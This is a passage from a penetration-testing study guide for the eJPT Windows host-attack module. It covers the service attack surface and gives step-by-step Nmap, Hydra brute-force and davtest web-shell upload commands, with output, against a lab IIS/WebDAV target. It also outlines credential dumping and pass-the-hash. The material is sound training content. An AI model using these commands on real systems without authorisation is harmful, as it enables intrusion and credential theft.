# eJPT Study Guide: Module 4.1.1 System/Host Based Attacks (Windows)

Source: INE eJPT course, module "4.1.1 Host and Network Penetration
Testing: System/Host Based Attacks (Windows)".

Order of blocks follows the order of the course screenshots, pages 1 to 72.

## 1. Module at a Glance

**Module name:** 4.1.1 Host and Network Penetration Testing: System/Host
Based Attacks (Windows).

**Exam domains fed:**

- Host and Network Penetration Testing (35 percent): this is the module's
  home domain. Every technique here is either initial access to a Windows
  host or privilege escalation on it.
- Host and Network Auditing (25 percent): the same services (IIS/WebDAV,
  SMB, RDP, WinRM) are what you audit for weak passwords, missing patches,
  and loose permissions.
- Assessment Methodologies (25 percent): the order of work here is the
  methodology itself. Scan, identify the service, match it to an exploit,
  exploit, escalate, dump credentials, move laterally.

**What the exam expects from this module:** you land on a Windows box and
you are expected to get in, get SYSTEM or Administrator, pull credentials
out of memory, and use those credentials on another host. The exam does
not reward knowing the name of a CVE. It rewards running the right command
against the right port and reading the output correctly.

**The 10 things to remember most:**

1. Windows attacks are service attacks first. IIS/WebDAV on 80/443, SMB on
   445, RDP on 3389, WinRM on 5985/5986. Find the service, then find the
   weakness in it.
2. Every Windows path ends the same way: session, `getuid`, privilege
   escalation, credential dump, lateral movement.
3. `getsystem` is not magic. It fails on patched and hardened hosts. When
   it fails, use a kernel exploit or token impersonation instead.
4. A low-privilege session is still valuable. LOCAL SERVICE and NETWORK
   SERVICE usually hold `SeImpersonatePrivilege`, which is enough to steal
   an Administrator token.
5. UAC is not the wall people think it is. If your user is in the local
   administrators group, a UAC bypass tool such as UACME turns a medium
   integrity shell into a high integrity one.
6. The SAM file is locked while Windows runs. Dump hashes from LSASS
   memory with kiwi or mimikatz. Do not try to copy the file.
7. An NTLM hash is a password for pass-the-hash purposes. You do not have
   to crack it to use it against SMB or WinRM.
8. `Unattend.xml` is a credential file. `C:\Windows\Panther\Unattend.xml`
   often holds the local Administrator password in base64, which is
   encoding, not encryption.
9. Alternate Data Streams hide a file inside another file on NTFS. `dir`
   does not show them. `dir /r` does.
10. `local_exploit_suggester` and Windows-Exploit-Suggester answer the same
    question from two sides: which missing patch can I use on this build.

**Skill checklist (I can ...):**

- I can explain the difference between a network attack and a host-based
  attack, and say when each one applies.
- I can name the five Windows services most often exploited and their
  default ports.
- I can detect WebDAV on an IIS server and read which HTTP methods it
  allows.
- I can brute-force a WebDAV login and test upload and execution with
  davtest.
- I can upload an ASP payload by hand with cadaver and with the Metasploit
  WebDAV module.
- I can brute-force SMB logins and get a SYSTEM shell with psexec.
- I can check a host for MS17-010 and exploit it with Metasploit or with
  AutoBlue.
- I can find RDP on a non-standard port, brute-force it, and log in with
  xfreerdp.
- I can check for BlueKeep and choose the exploit target that matches the
  hypervisor.
- I can brute-force WinRM with crackmapexec and get a shell with
  evil-winrm.
- I can find a kernel exploit with a suggester and run it by hand.
- I can bypass UAC with UACME and prove the new privilege level.
- I can impersonate another user's token with incognito.
- I can hide a payload in an alternate data stream and explain why it
  works.
- I can dump SAM hashes, LSA secrets, and logon passwords with kiwi and
  mimikatz.
- I can pass the hash with Metasploit psexec, crackmapexec, and smbclient.

> **REMEMBER:** Everything in this guide is for authorized labs and legal
> practice only. Only attack systems you own or have written permission to
> test.

## 2. Big Picture Map

This module covers two phases of the penetration test, not one. The first
half is initial access through a Windows service. The second half is what
you do after you already have a session: escalate, dump, and move.

```text
 1 Scoping
   |
 2 Recon and scanning (hosts, ports, service versions)
   |
 3 Enumeration (users, shares, web paths, RDP/WinRM presence)
   |
 4 Vulnerability assessment (match version to CVE or exploit)
   |
 5 EXPLOITATION <==== THIS MODULE STARTS HERE
   |  IIS/WebDAV, SMB, RDP, WinRM, Rejetto HFS, BadBlue
   v
 6 Foothold (low-privilege session)
   |
 7 PRIVILEGE ESCALATION <==== THIS MODULE
   |  kernel exploit, UAC bypass, token impersonation
   v
 8 Credential dumping (SAM, LSA secrets, LSASS memory)
   |
 9 Lateral movement (pass-the-hash, PsExec, SMB shares)
   |
10 Reporting
```

| Phase | What you do here | What you keep |
|-------|------------------|---------------|
| Exploitation | Break in through a service | Session and `getuid` |
| Privilege escalation | Kernel, UAC, or token abuse | SYSTEM or Administrator |
| Credential dumping | Read SAM, LSA, LSASS | Hashes and clear text |
| Lateral movement | Reuse hashes on new hosts | Second and third host |

The important habit: after every step, write down the exact identity you
hold. `getuid` before escalation, `getuid` after escalation, and the hash
you dumped. Exam questions ask for those values, and you cannot rebuild
them from memory two hours later.

**Where this module sits in the course.** The course outline on page 1
lists twelve topics. This module covers the first seven, all Windows:

1. Introduction to system/host based attacks.
2. Overview of Windows vulnerabilities.
3. Exploiting Windows vulnerabilities.
4. Windows privilege escalation.
5. Windows file system vulnerabilities.
6. Windows credential dumping.
7. Windows lateral movement.

The last five are the Linux half, covered in module 4.1.2: overview of
Linux vulnerabilities, exploiting Linux vulnerabilities, Linux privilege
escalation, Linux file system vulnerabilities, and Linux credential
dumping. The structure is deliberately parallel, so the Windows habits you
build here transfer directly.

## 3. Concept-by-Concept Guide

### 3.1 What System/Host Based Attacks Are

**In one line:** A host-based attack targets the operating system itself,
not the network around it, and it usually starts after you already have a
way into the internal network.

**Theory in simple words.** A network attack goes after the path between
machines: a router, a firewall rule, a protocol on the wire. A host-based
attack goes after the machine at the end of that path: its kernel, its
services, its user accounts, its files. The notes put it plainly: these
attacks are "primarily focused on exploiting inherent vulnerabilities on
the target OS."

Analogy: a network attack is picking the lock on the front door of an
office building. A host-based attack is what you do once you are inside a
room: reading the papers on the desk, finding the key to the safe, and
changing the name on the door so nobody questions you.

**How it works:**

1. You already have some access to the internal network, often through a
   web application, a VPN, or a first compromised host.
2. You identify which operating system each target runs, because a Windows
   exploit does nothing on Linux and the reverse is also true.
3. You enumerate the services that operating system exposes: SMB, RDP,
   WinRM, IIS, and the web applications on top of them.
4. You match each service and version to a known weakness: a missing
   patch, a default credential, a misconfiguration, or a design flaw.
5. You exploit it to get a session.
6. You escalate from the account you landed as to SYSTEM or Administrator.
7. You dump credentials and reuse them on other hosts.

**Why the notes stress this.** Most beginners stop at "port 445 is open"
and move on. The exam does not. An open SMB port with weak credentials is
worth more than ten open ports you never touched, because SMB leads to a
session, a session leads to hashes, and hashes lead to the next host.

**Where the attack surface lives:**

| Surface | What you attack | Typical result |
|---------|-----------------|----------------|
| Web server | IIS, WebDAV, HFS, BadBlue | Web shell or session |
| File sharing | SMB, PsExec | SYSTEM shell |
| Remote desktop | RDP, BlueKeep | GUI access or kernel RCE |
| Remote management | WinRM | PowerShell shell |
| Local OS | Kernel, UAC, tokens | Privilege escalation |
| Files and config | NTFS streams, unattend.xml | Hidden payload, password |

**Lab question angle:** "Which operating system is running on the target?"
or "What service on port 445 can be abused to run commands?" You answer
the first from an Nmap service scan or an SMB banner, and the second by
naming SMB and the tool you used, usually psexec.

**Why it works and how defenders stop it:** operating systems ship with
services enabled for convenience, and convenience means reachable
interfaces. Defenders reduce the surface by disabling unused services,
patching promptly, enforcing strong unique passwords, and removing local
administrator rights from normal users.

**Memory aid:** Network attack gets you into the building. Host attack
gets you into the safe.

### 3.2 The Windows Vulnerability Landscape

**In one line:** Windows is the most attacked desktop and server operating
system because it is the most common, it is written in C, and it ships in
a secure-by-default-off configuration.

**The history in one paragraph.** Windows holds a market share of 70
percent or more as of 2021, so it is the biggest target by volume. Over
the last 15 years it has produced severe vulnerabilities at a steady rate,
from MS08-067 (Conficker) to MS17-010 (EternalBlue). Because the install
base is so large, most of those bugs have public exploit code, which makes
them straightforward to use.

**Theory in simple words.** The notes give three structural reasons why
Windows keeps producing exploitable bugs:

1. It is written in C, so memory-safety bugs (buffer overflows, arbitrary
   code execution) are possible by design.
2. It is not configured to run securely out of the box. Someone has to
   harden it deliberately.
3. New vulnerabilities are not patched instantly, and the Windows
   install base is fragmented across versions, so old unpatched systems
   stay alive for years.

Analogy: think of Windows as a very popular model of car. Because there
are millions on the road, every mechanic, thief, and researcher knows
exactly how it is built. Some owners service it every year. Many do not.

**The fragmentation point matters for the exam.** A vulnerability in
Windows 7 does not exist in Windows 10. That is why the first thing you do
on a Windows target is establish the exact version and build number, not
just "Windows."

**How it works:**

1. Fingerprint the version: Nmap `-sV`, SMB banners, RDP certificate
   details, or `systeminfo` once you have a shell.
2. Map the build to a patch level. Build 7601 is Windows 7 SP1. Build
   9600 is Windows 8 or Server 2012. Build 17763 is Windows 10 or Server
   2019, version 1809.
3. Compare that patch level against known vulnerabilities.
4. Pick an exploit that matches the build and the architecture (x86 or
   x64).
5. Exploit, then confirm the identity you landed as.

**Types of Windows vulnerabilities (from the notes):**

| Type | What it means in practice |
|------|---------------------------|
| Information disclosure | Leaks data you should not see, like a version |
| Buffer overflow | Bad input overwrites memory and can run attacker code |
| Remote code execution | Run code on the target without touching it |
| Privilege escalation | Turn a normal account into Administrator or SYSTEM |
| Denial of Service | Consume CPU, RAM, or network until the host fails |

**ADDED CONTEXT:** the notes also mention cross-platform vulnerabilities
(SQL injection on a Windows-hosted web app) and physical attacks (theft,
malicious USB devices). Both are real, but the exam focuses on the remote
and local software paths above. Treat the table as the priority order.

**Worked example.** You scan a host and see `445/tcp open microsoft-ds`
with no version. You run an SMB script scan and the RDP certificate on
3389 reports `Product_Version: 10.0.17763`. That build is Windows Server
2019 or Windows 10 1809. You now know two things: MS17-010 EternalBlue
does not apply to this build by default, and you should look at SMB
credentials and WinRM instead of a kernel SMB exploit.

**Lab question angle:** "What is the exact OS version of the target?" The
answer is a build number, not a marketing name. Get it from `systeminfo`,
from an RDP certificate, or from an SMB script.

**Why it works and how defenders stop it:** memory-unsafe languages plus a
huge install base plus slow patching equals a permanent supply of
exploitable bugs. Defenders respond with patch management, application
allow-listing, exploit protection features, and removing unnecessary
services.

**Memory aid:** Version first, exploit second. A build number is worth
more than a CVE name.

### 3.3 Frequently Exploited Windows Services

**In one line:** Five Windows services carry most of the practical attack
surface, and each one has a default port you should recognize instantly.

**Theory in simple words.** A service is a program that runs in the
background and listens for connections. Windows ships with many. The five
below are the ones that appear again and again in penetration tests
because they either authenticate users, move files, or run commands.

| Service | Ports | Purpose |
|---------|-------|---------|
| Microsoft IIS | TCP 80/443 | Microsoft web server for sites and apps |
| WebDAV | TCP 80/443 | HTTP extension that makes a web server a file server |
| SMB/CIFS | TCP 445 | File and printer sharing on a local network |
| RDP | TCP 3389 | Graphical remote desktop access |
| WinRM | TCP 5985/5986 | Remote management over HTTP and HTTPS |

**How each one becomes an attack path:**

1. **IIS** hosts `.asp`, `.aspx`, `.config`, and `.php` files. If you can
   write one of those into a web-accessible folder, you can run code.
2. **WebDAV** lets authenticated users upload, move, copy, and delete
   files. If you have credentials, you can upload a web shell.
3. **SMB** authenticates users and shares files. Weak credentials plus
   PsExec equals a SYSTEM shell. A missing SMBv1 patch equals EternalBlue.
4. **RDP** needs a real account and a clear-text password. Brute-force it,
   or exploit the protocol itself with BlueKeep.
5. **WinRM** accepts PowerShell remoting. Valid credentials plus
   `evil-winrm` equals an interactive shell.

> **EXAM TIP:** When you see 5985 open, think WinRM and crackmapexec
> before you think about anything else. It is one of the fastest paths
> from "open port" to "shell" in a Windows lab.

**ADDED CONTEXT:** SMB originally ran over NetBIOS on port 139, and you
will still see 139 open on older hosts. Modern SMB uses 445 directly.
Seeing both open is normal and tells you the host is old enough to keep
NetBIOS around.

**Worked example.** A scan returns 80, 135, 139, 445, 3389, and 5985. You
now have four candidate paths: WebDAV on 80, SMB credentials on 445, RDP
brute-force on 3389, and WinRM brute-force on 5985. You try the cheapest
one first, which is usually a credential brute-force against SMB or WinRM,
because it needs no exploit and no crash risk.

**Lab question angle:** "Which port is used by WinRM?" or "Which service
on this host can be used for remote command execution without an
exploit?" The answers are 5985/5986 and WinRM with valid credentials.

**Why it works and how defenders stop it:** these services exist to accept
remote identity and remote commands, so they must be reachable. Defenders
restrict them to management networks, require strong authentication, enable
SMB signing, disable SMBv1, and patch.

**Memory aid:** 80 web, 445 files, 3389 screen, 5985 shell.

### 3.4 IIS and WebDAV

**In one line:** IIS is Microsoft's web server, and WebDAV is an HTTP
extension that lets authenticated users write files to it, which is
exactly what an attacker needs to upload a web shell.

**Theory in simple words.** IIS (Internet Information Services) is a
proprietary, extensible web server that ships with Windows NT family
systems. It hosts static pages and dynamic applications written in
ASP.NET or PHP, and it normally listens on 80 and 443. The file
extensions that matter for exploitation are `.asp`, `.aspx`, `.config`,
and `.php`, because IIS will execute them rather than serve them as text.

WebDAV (Web-based Distributed Authoring and Versioning) is a set of
extensions to HTTP that lets users collaboratively edit and manage files
on a remote web server. In practice it turns IIS into a file server that
speaks HTTP. It runs on top of IIS on ports 80 and 443, and it requires a
username and password.

Analogy: IIS is a reception desk that will read out any document you hand
it. WebDAV is the mail slot next to the desk that lets you post your own
document into the pile. If the receptionist reads `.asp` documents out
loud by executing them, then posting one is the whole attack.

**How the exploitation process works (from the notes):**

1. Identify whether WebDAV is configured on the IIS server.
2. Brute-force the WebDAV login to find valid credentials.
3. Authenticate with those credentials.
4. Upload a malicious `.asp` payload.
5. Request the payload over HTTP so IIS executes it, which gives you
   command execution or a reverse shell.

**Why WebDAV is a strong target.** It is a legitimate feature, so it is
rarely blocked. It authenticates with basic HTTP auth, so Hydra can
brute-force it. It accepts `PUT`, so you can write a file. And IIS
executes `.asp`, so the file you wrote becomes code.

**The two tools the notes introduce:**

- **davtest** scans, authenticates to, and exploits a WebDAV server. It
  uploads a set of test files with different extensions and reports which
  ones can be uploaded and which ones execute. It is pre-installed on
  Kali and Parrot.
- **cadaver** is a command-line WebDAV client. It supports upload,
  download, on-screen display, in-place editing, namespace operations
  (move and copy), collection creation and deletion, property
  manipulation, and resource locking. It is also pre-installed on Kali
  and Parrot.

**Worked example.** You scan `10.2.17.124` and see IIS 10.0 on port 80
with `PROPFIND`, `PUT`, `DELETE`, and `MOVE` in the allowed methods. That
combination is the signature of WebDAV. You run `http-enum`, which finds
`/webdav/` returning 401. You brute-force it, get `bob` with
`password_123321`, confirm with davtest that `.asp` uploads and executes,
then upload a Meterpreter ASP payload with cadaver and catch the session.

**Lab question angle:** "Which HTTP method indicates that WebDAV is
enabled?" The answer is `PROPFIND`, often together with `PUT`, `DELETE`,
`MKCOL`, `COPY`, `MOVE`, `LOCK`, and `UNLOCK`. A normal web server almost
never allows these.

**Why it works and how defenders stop it:** WebDAV is designed to let
authenticated users write files, and IIS is designed to execute server-side
extensions. Together they turn "write permission" into "code execution."
Defenders disable WebDAV when it is not needed, remove write permission
from the web root, block dangerous extensions, and use strong passwords.

**Memory aid:** WebDAV is a mail slot into a web server that executes what
you post.

### 3.5 Discovering WebDAV with Nmap and http-enum

**In one line:** You confirm WebDAV by looking for its HTTP methods and by
finding a WebDAV folder that answers with 401.

**Theory in simple words.** A normal web server answers `GET`, `HEAD`, and
`POST`. WebDAV adds a set of authoring methods: `PROPFIND` to list
properties, `MKCOL` to make a collection (folder), `PUT` to upload,
`DELETE` to remove, `COPY` and `MOVE` to rearrange, and `LOCK` and
`UNLOCK` to control concurrent edits. If a server allows those methods,
WebDAV is almost certainly installed.

The second signal is a folder that returns `401 Unauthorized` instead of
`404 Not Found`. A 401 means the folder exists and is protected, which is
exactly what a WebDAV share looks like before you authenticate.

**How it works:**

1. Run a service and default-script scan against the web port.
2. Read the `http-methods` script output. Look for `PROPFIND`, `PUT`,
   `DELETE`, `MKCOL`, `COPY`, `MOVE`, `LOCK`, `UNLOCK`.
3. Read the `http-webdav-scan` script output. It names the server type and
   lists the allowed and public options.
4. Run `http-enum` to find the actual WebDAV path, usually `/webdav/`.
5. Note the status code on that path. 401 means "exists, needs
   credentials." 200 means "open, no credentials needed."

**Hands-on.** Tool: Nmap with the `http-methods`, `http-webdav-scan`, and
`http-enum` NSE scripts. Nmap is already covered in Module 1.2, so this
block only covers the WebDAV-specific parts.

Purpose: full service scan with default scripts against the web target.

```bash
nmap -sV -sC 10.2.17.124
```

The exact command line is not visible in the screenshot, which starts in
the middle of the output. `-sV -sC` is the reconstruction that produces
the output shown, because `http-methods`, `http-webdav-scan`, and
`http-server-header` are all default-category scripts. Verify against your
own run.

Part-by-part:

| Part | Meaning |
|------|---------|
| `-sV` | Probe each open port and identify the service and version |
| `-sC` | Run the default NSE scripts, including HTTP |
| `10.2.17.124` | Target address |

Sample output (abridged to the web port):

```text
Nmap scan report for 10.2.17.124
Host is up (0.0029s latency).
Not shown: 994 closed ports
PORT     STATE SERVICE     VERSION
80/tcp   open  http        Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE COPY PROPFIND LOCK UNLOCK
    PROPPATCH MKCOL PUT DELETE MOVE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Did not follow redirect to /Default.aspx
| http-webdav-scan:
|   Server Type: Microsoft-IIS/10.0
|   WebDAV type: Unknown
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, POST, COPY, PROPFIND,
    LOCK, UNLOCK
|   Public Options: OPTIONS, TRACE, GET, HEAD, POST, PROPFIND,
    PROPPATCH, MKCOL, PUT, DELETE, COPY, MOVE, LOCK, UNLOCK
|_  Server Date: Fri, 24 Dec 2021 01:12:51 GMT
135/tcp  open  msrpc       Microsoft Windows RPC
139/tcp  open  netbios-ssn Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
```

Long output lines are wrapped here for width. The terminal prints each
script line on one line.

The full scan also shows 3389 with `rdp-ntlm-info`, which names the target
`DOTNETGOAT` and reports `Product_Version: 10.0.17763`. That gives you the
host name and the build without a single credential.

How to read it line by line:

- `Microsoft IIS httpd 10.0` is the web server and version. IIS 10.0 means
  Windows 10 or Server 2016 and later.
- `Potentially risky methods` is Nmap's warning list. `PROPFIND` and
  `MKCOL` are WebDAV-only. `PUT` and `DELETE` mean write access is
  possible.
- `WebDAV type: Unknown` means the server did not advertise a specific
  WebDAV product string. It does not mean WebDAV is absent.
- `Allowed Methods` is what the server says it accepts. `Public Options`
  is what it advertises in the `OPTIONS` response. The second list is
  usually longer and more accurate.
- `Server Date` is useful for clock comparison, not for exploitation.

Purpose: find the WebDAV directory path.

```bash
nmap -sV -p 80 --script=http-enum 10.2.17.124
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `-sV` | Version detection on the scanned port |
| `-p 80` | Only scan port 80, which keeps the run fast |
| `--script=http-enum` | Run the directory and file enumeration script |
| `10.2.17.124` | Target address |

Sample output:

```text
Starting Nmap 7.91 ( https://nmap.org ) at 2021-12-24 06:44 IST
Nmap scan report for 10.2.17.124
Host is up (0.0032s latency).
PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 10.0
| http-enum:
|_  /webdav/: Potentially interesting folder (401 Unauthorized)
|_http-server-header: Microsoft-IIS/10.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

How to read it: `/webdav/` exists and returns 401. That single line is the
finding. It tells you the path, that authentication is required, and that
the folder is worth attacking. `http-enum` checks a fixed list of common
paths, so a hit here is a real directory, not a guess.

**Useful variations:**

```bash
nmap -p 80 --script http-webdav-scan 10.2.17.124
nmap -p 80 --script http-methods --script-args \
http-methods.test-all 10.2.17.124
```

The first runs only the WebDAV scanner. The second actively tests every
method instead of trusting the `OPTIONS` reply, which catches servers that
under-report what they accept.

**Common mistakes and fixes:**

- Treating `WebDAV type: Unknown` as "no WebDAV." Fix: trust the method
  list, not the product string.
- Scanning only 443 because the site redirects. Fix: scan both 80 and 443;
  WebDAV is often only configured on one of them.
- Assuming a 401 means "dead end." Fix: a 401 is the invitation. Move to
  credential brute-force.

**Worked example.** You see IIS 10.0 on 80 and the method list includes
`PROPFIND`. You run `http-enum` and get `/webdav/` with 401. You write
down: target, path, auth type (Basic, from the realm string), and the
method list. That note is what you will use in the next three steps.

**Lab question angle:** "What is the name of the WebDAV directory on the
target?" or "Which HTTP status code does the WebDAV folder return before
authentication?" The answers come from the `http-enum` line: the path and
the 401.

**Why it works and how defenders stop it:** WebDAV advertises its methods
because clients need to discover them, and it returns 401 rather than 404
because the folder is real. Defenders hide the surface by disabling
WebDAV, blocking `PROPFIND` at the reverse proxy, and returning 404 for
protected paths.

**Memory aid:** PROPFIND on the menu means WebDAV in the kitchen.

### 3.6 Brute-Forcing WebDAV with Hydra

**In one line:** WebDAV uses HTTP Basic authentication, so Hydra can guess
usernames and passwords against it with the `http-get` module.

**Theory in simple words.** Basic authentication sends a username and
password with every request, encoded in base64. That is not encryption,
and it is trivially scriptable. Hydra takes a list of users, a list of
passwords, and a URL, and tries every combination until the server stops
answering 401.

Analogy: a bouncer who checks a name against a list on every single visit.
If you stand there and read names off a phone book one at a time, sooner
or later one of them is on the list.

**How it works:**

1. Confirm the target path returns 401 and uses Basic auth.
2. Pick a user list and a password list.
3. Run Hydra with the `http-get` module against the full path.
4. Read the result line. A hit prints `login:` and `password:`.
5. If nothing is found, widen the lists or try a different path.

**Hands-on.** Tool: Hydra, the parallel network login cracker. It ships on
Kali. The notes use the Metasploit wordlists that are also on Kali.

Purpose: brute-force the WebDAV login.

```bash
hydra -L /usr/share/wordlists/metasploit/common_users.txt \
-P /usr/share/wordlists/metasploit/common_passwords.txt \
10.2.17.124 http-get /webdav/
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `-L <file>` | File of usernames, one per line |
| `-P <file>` | File of passwords, one per line |
| `10.2.17.124` | Target address |
| `http-get` | Hydra module for HTTP Basic auth on a GET request |
| `/webdav/` | Path to attack, with the trailing slash |

Sample output (this run found nothing):

```text
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak
Hydra starting at 2021-12-24 06:48:57
[DATA] max 16 tasks per 1 server, overall 16 tasks,
400 login tries (1:8/p:50), ~25 tries per task
[DATA] attacking http-get://10.2.17.124:80/webdav/
1 of 1 target completed, 0 valid password found
Hydra finished at 2021-12-24 06:49:00
```

How to read it:

- `1:8/p:50` means 8 usernames and 50 passwords, so 400 combinations.
- `max 16 tasks` is Hydra's parallelism. It finished in about three
  seconds, which is normal for a small list.
- `0 valid password found` is a real negative. The lists did not contain
  the credential.

**What the notes do next.** The course already knows the credential from
the lab brief: `bob` with `password_123321`. The brute-force run is shown
to demonstrate the technique, not to find that specific password. In a
real lab you would widen the lists, add `-t 4` to slow down, or try the
username as the password.

**Useful variations:**

```bash
hydra -l bob -P /usr/share/wordlists/metasploit/common_passwords.txt \
10.2.17.124 http-get /webdav/
hydra -L users.txt -P pass.txt -t 4 -f 10.2.17.124 http-get /webdav/
hydra -L users.txt -P pass.txt -s 8080 10.2.17.124 http-get /webdav/
```

- `-l bob` tests a single username, which is much faster when you already
  suspect the account.
- `-t 4` limits parallel connections, which avoids lockouts and rate
  limits.
- `-f` stops at the first valid pair.
- `-s 8080` changes the port.

**Common mistakes and fixes:**

- Forgetting the trailing slash on `/webdav/`. Fix: match the exact path
  that returned 401.
- Using `http-post-form` on a Basic auth endpoint. Fix: Basic auth needs
  `http-get`.
- Hammering with the default 16 threads against a real server. Fix: use
  `-t 4` and expect it to take longer.

**Worked example.** You know the path is `/webdav/` and the realm string
is `10.2.17.124`. You run Hydra with the Metasploit lists, get nothing,
then try `bob` with a short password list and get
`[80][http-get] host: 10.2.17.124 login: bob password: password_123321`.
You write the pair down and move to davtest.

**Lab question angle:** "What are the valid WebDAV credentials?" The
answer is the `login:` and `password:` pair from the Hydra hit line.

**Why it works and how defenders stop it:** Basic auth has no lockout by
default and no rate limit at the application layer. Defenders add account
lockout, rate limiting, multi-factor authentication, and network-level
restrictions on the WebDAV path.

**Memory aid:** WebDAV plus Basic auth equals Hydra `http-get`.

### 3.7 davtest: What Can I Upload and What Will Execute

**In one line:** davtest uploads a set of test files with different
extensions to a WebDAV server and tells you which ones upload and which
ones actually execute.

**Theory in simple words.** Being able to upload a file is not the same as
being able to run it. A server might accept `PUT` for `.txt` and reject
`.asp`, or accept `.asp` but serve it as plain text. davtest answers both
questions in one run: it creates a random directory, uploads one file per
extension, then requests each file and checks whether the server executed
it.

Analogy: you are testing which items a vending machine will actually
dispense, not which ones fit in the slot.

**How it works:**

1. davtest connects to the URL. Without credentials it fails with
   `OPEN FAIL` and the 401 reason.
2. With `-auth user:pass` it opens the collection.
3. It creates a random directory named `DavTestDir_<random>`.
4. It uploads a test file for each extension: `txt`, `jsp`, `aspx`,
   `asp`, `pl`, `jhtml`, `cgi`, `cfm`, `html`, `shtml`, `php`.
5. It requests each uploaded file and reports `EXEC <ext> SUCCEED` or
   `EXEC <ext> FAIL`.
6. It leaves the files behind, which is useful evidence and also a cleanup
   problem.

**Hands-on.** Tool: davtest, a WebDAV scanner and exploitation helper,
pre-installed on Kali and Parrot.

Purpose: test the connection without credentials, to confirm auth is
required.

```bash
davtest -url http://10.2.17.124/webdav
```

Sample output:

```text
Testing DAV connection
OPEN FAIL: http://10.2.17.124/webdav Unauthorized.
Basic realm="10.2.17.124"
```

How to read it: `OPEN FAIL` plus `Unauthorized` plus the realm string
confirms Basic auth is enforced. The realm is the label the server shows
in the login prompt. It is not a username.

Purpose: test upload and execution with the credentials you found.

```bash
davtest -auth bob:password_123321 -url http://10.2.17.124/webdav
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `-auth user:pass` | Credentials in `username:password` form |
| `-url <url>` | Full URL of the WebDAV collection |
| `-uploadfile <file>` | Optional: upload one specific file instead of tests |
| `-uploadloc <path>` | Optional: where to place the uploaded file |

Sample output (abridged after the first execution result):

```text
Testing DAV connection
OPEN SUCCEED: http://10.2.17.124/webdav
NOTE Random string for this session: U3tigmD3SFfZz
Creating directory
MKCOL SUCCEED: Created
  http://10.2.17.124/webdav/DavTestDir_U3tigmD3SFfZz
Sending test files
PUT txt SUCCEED: .../davtest_U3tigmD3SFfZz.txt
PUT jsp SUCCEED: .../davtest_U3tigmD3SFfZz.jsp
PUT aspx SUCCEED: .../davtest_U3tigmD3SFfZz.aspx
PUT asp SUCCEED: .../davtest_U3tigmD3SFfZz.asp
PUT pl SUCCEED: .../davtest_U3tigmD3SFfZz.pl
PUT jhtml SUCCEED: .../davtest_U3tigmD3SFfZz.jhtml
PUT cgi SUCCEED: .../davtest_U3tigmD3SFfZz.cgi
PUT cfm SUCCEED: .../davtest_U3tigmD3SFfZz.cfm
PUT html SUCCEED: .../davtest_U3tigmD3SFfZz.html
PUT shtml SUCCEED: .../davtest_U3tigmD3SFfZz.shtml
PUT php SUCCEED: .../davtest_U3tigmD3SFfZz.php
Checking for test file execution
EXEC txt SUCCEED: .../davtest_U3tigmD3SFfZz.txt
EXEC jsp FAIL
```

The screenshot ends here. The remaining `EXEC` lines are not in the frame.

How to read it:

- `OPEN SUCCEED` means the credentials work and the collection is writable.
- `MKCOL SUCCEED` means you can create directories, which is a strong sign
  of full write access.
- Every `PUT ... SUCCEED` means the extension is not blocked on upload.
  This server accepts all eleven.
- `EXEC txt SUCCEED` is expected: a text file is served, so the request
  succeeds. It does not mean code ran.
- `EXEC jsp FAIL` means IIS is not configured for JSP, which is normal on
  Windows. The interesting result is `EXEC asp` and `EXEC aspx`, because
  those are the extensions IIS actually executes.

> **TRAP:** `EXEC txt SUCCEED` is not a win. davtest reports a successful
> HTTP fetch as `SUCCEED` even when the server only returned the file as
> text. Only `asp`, `aspx`, and `php` results tell you that code ran.

**Useful variations:**

```bash
davtest -auth bob:password_123321 -url http://10.2.17.124/webdav \
-uploadfile /usr/share/webshells/asp/webshell.asp
davtest -auth bob:password_123321 -url http://10.2.17.124/webdav \
-uploadloc /webdav/shell.asp
```

The first uploads one specific file instead of the test set. The second
controls where the file lands, which matters when you already know the
path you want.

**Common mistakes and fixes:**

- Running davtest without `-auth` and concluding WebDAV is broken. Fix:
  add the credentials.
- Reading `EXEC txt SUCCEED` as code execution. Fix: look for `asp` or
  `aspx`.
- Leaving the `DavTestDir_*` folders behind. Fix: delete them with cadaver
  or `curl -X DELETE` when you are done, because they are evidence of your
  test.

**Worked example.** davtest opens with `bob`, creates
`DavTestDir_U3tigmD3SFfZz`, uploads all eleven extensions, and reports
`EXEC txt SUCCEED` then `EXEC jsp FAIL`. You infer that IIS will execute
`asp` and `aspx`, because that is what IIS does by default, and you plan
to upload an ASP payload next.

**Lab question angle:** "Which file extension can be uploaded and executed
on the WebDAV server?" The answer is the extension with `EXEC ... SUCCEED`
that the server actually runs, normally `asp` or `aspx` on IIS.

**Why it works and how defenders stop it:** WebDAV trusts authenticated
users to write files, and IIS trusts its own extension mappings to execute
them. Defenders remove write permission from the web root, block script
extensions in upload directories, and run the web root with a
low-privilege account.

**Memory aid:** davtest answers two questions: can I write it, and will it
run.

### 3.8 cadaver: Uploading a Web Shell by Hand

**In one line:** cadaver is a command-line WebDAV client that behaves like
FTP, so you can log in, list the folder, and `put` a file.

**Theory in simple words.** Once you have credentials and you know the
server executes `.asp`, you need a client that speaks WebDAV. cadaver
gives you an interactive prompt with `ls`, `cd`, `put`, `get`, `mkcol`,
`delete`, `move`, and `copy`. It is the manual equivalent of what the
Metasploit module does automatically.

Analogy: davtest is the inspector who tells you which doors open. cadaver
is the person who walks through the door carrying the box.

**How it works:**

1. Start cadaver with the WebDAV URL.
2. Enter the username and password when prompted.
3. List the collection to see what is already there.
4. Upload your payload with `put`.
5. Confirm the upload succeeded and note the exact URL of the file.
6. Request the file over HTTP to trigger execution.

**Hands-on.** Tool: cadaver, a WebDAV client for Unix-like systems,
pre-installed on Kali.

Purpose: confirm the tool is installed and read its options.

```bash
cadaver --help
```

Sample output:

```text
Usage: cadaver [OPTIONS] http://hostname[:port]/path
        Port defaults to 80, path defaults to '/'
Options:
 -t, --tolerant          Allow cd/open into non-WebDAV collection.
 -r, --rcfile=FILE       Read script from FILE instead of ~/.cadaverrc.
 -p, --proxy=PROXY[:PORT] Use proxy host PROXY and optional port PORT.
 -V, --version           Display version information.
